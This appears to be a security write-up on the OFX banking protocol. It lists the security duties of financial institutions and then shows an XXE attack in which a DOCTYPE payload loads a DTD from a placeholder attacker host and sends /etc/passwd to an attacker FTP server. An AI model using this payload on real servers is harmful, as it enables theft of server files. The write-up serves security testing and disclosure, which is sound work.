Naturally, a range of security issues can present themselves.

The majority of security responsibilities outlined by the OFX protocol standard fall on the shoulders of the FI. 

These include, but are not limited to:

1. User operations, like who is authorised to transfer money, and how much, and from what account. 
2. User operations like allowed limits on withdrawals or number of withdrawals.
3. Context-Sensitive requirements around unusual history.
4. Typical application security concerns around data validation, typical XML security risks need to be looked for in particular.
5. Proper certificates rooted in an acceptable CA at the channel level. 
6. Replay attacks 
7. The protocol contains a number of platform specific risks, including addressing the risk of replay attacks, and proper password transmission. This is guaranteed by setting 'OFXSEC' to 'TYPE 1' - detailed below. (v 2.2 Specification - P.97) :
 
### Header Required

You'll get preciesly nowhere without setting this as a bare minimum in your requests:

`<?xml version="1.0"?><?OFX OFXHEADER="200" VERSION="202" SECURITY="NONE" OLDFILEUID="NONE" NEWFILEUID="NONE"?> `
 
##  XXE

The following request was used to prompt the vulnerable server into loading the malicious DTD file: 
`<!DOCTYPE a [<!ENTITY % asd SYSTEM "http://your.command.box/ftp.dtd"> %asd; %rrr;]>`
![](https://i.imgur.com/7hsJzSP.png)

The server then downloaded and processed the malicious DTD file:
![](https://i.imgur.com/oKBo9ni.png)

The file content"
![](https://i.imgur.com/8BWPXuG.png)

After the XML parser processed the malicious file it sent the content of /etc/passwd to the attacker controlled FTP server:

![](https://i.imgur.com/UW385k6.png)